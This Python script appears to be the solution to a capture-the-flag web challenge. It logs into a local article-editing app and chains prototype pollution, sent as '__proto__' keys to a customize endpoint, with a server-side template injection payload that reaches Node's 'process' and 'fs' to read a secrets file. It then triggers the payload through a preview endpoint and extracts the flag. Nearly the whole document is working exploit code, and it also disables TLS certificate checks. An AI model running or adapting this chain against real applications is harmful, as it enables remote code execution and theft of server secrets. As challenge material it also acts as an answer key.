import http.client
import json
import re
import sys
import urllib.parse


def parse_base(base_url):
    u = urllib.parse.urlsplit(base_url)
    scheme = u.scheme or "http"
    host = u.hostname
    port = u.port or (443 if scheme == "https" else 80)
    return scheme, host, port


class Client:
    def __init__(self, base_url):
        self.scheme, self.host, self.port = parse_base(base_url)
        self.cookie = None

    def _connect(self):
        if self.scheme == "https":
            import ssl
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            return http.client.HTTPSConnection(self.host, self.port, context=ctx, timeout=10)
        return http.client.HTTPConnection(self.host, self.port, timeout=10)

    def request(self, method, path, body=None, headers=None, is_json=False):
        conn = self._connect()
        hdrs = dict(headers or {})
        if self.cookie:
            hdrs.setdefault("Cookie", self.cookie)
        data = None
        if body is not None:
            if is_json:
                data = json.dumps(body).encode("utf-8")
                hdrs.setdefault("Content-Type", "application/json")
            else:
                data = urllib.parse.urlencode(body).encode("utf-8")
                hdrs.setdefault("Content-Type", "application/x-www-form-urlencoded")
            hdrs["Content-Length"] = str(len(data))
        conn.request(method, path, body=data, headers=hdrs)
        resp = conn.getresponse()
        raw = resp.read()
        set_cookie = resp.getheader("Set-Cookie")
        if set_cookie:
            self.cookie = set_cookie.split(";")[0]
        conn.close()
        return resp.status, dict(resp.getheaders()), raw.decode("utf-8", errors="replace")


def main():
    base_url = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:18300/"
    username = sys.argv[2] if len(sys.argv) > 2 else "editor"
    password = sys.argv[3] if len(sys.argv) > 3 else "presskit123"

    c = Client(base_url)

    print("[*] logging in...")
    status, _, _ = c.request("POST", "/login", body={"username": username, "password": password})
    if not c.cookie:
        print(f"    login failed (status {status})")
        sys.exit(1)
    print("    ok, cookie acquired")

    print("[*] confirming false leads have no effect (isAdmin/debug/role)...")
    c.request(
        "POST",
        "/api/articles/1/customize",
        body={"options": {"__proto__": {"isAdmin": True, "debug": True, "role": "admin"}}},
        is_json=True,
    )
    status, _, body = c.request("GET", "/api/articles/2/config")
    resolved = json.loads(body).get("resolved", {})
    print(f"    resolved config on an unrelated article now shows: {resolved}")
    print("    (isAdmin/debug/role leak through, but nothing in the app actually reads them)")

    print("[*] polluting Object.prototype.raw with an SSTI payload via /customize...")
    ssti_payload = (
        '{{ "".constructor.constructor("return process")().mainModule'
        '.require("fs").readFileSync("/run/secrets/hacktoday_flag","utf8") }}'
    )
    status, _, body = c.request(
        "POST",
        "/api/articles/1/customize",
        body={"options": {"__proto__": {"raw": ssti_payload}}},
        is_json=True,
    )
    print(f"    customize status {status}: {body}")

    print("[*] triggering 'Preview as Website' on a DIFFERENT, never-customized article...")
    status, _, body = c.request("POST", "/api/articles/4/preview", is_json=True)
    print(f"    preview status {status}")
    try:
        html = json.loads(body).get("html", "")
    except json.JSONDecodeError:
        html = body

    print("\n--- rendered output ---")
    print(html)

    match = re.search(r"HackToday26\{[^}]+\}", html)
    if match:
        print(f"\nFLAG: {match.group(0)}")
    else:
        print("\n[-] flag pattern not found in output - check the target manually")
        sys.exit(1)


if __name__ == "__main__":
    main()
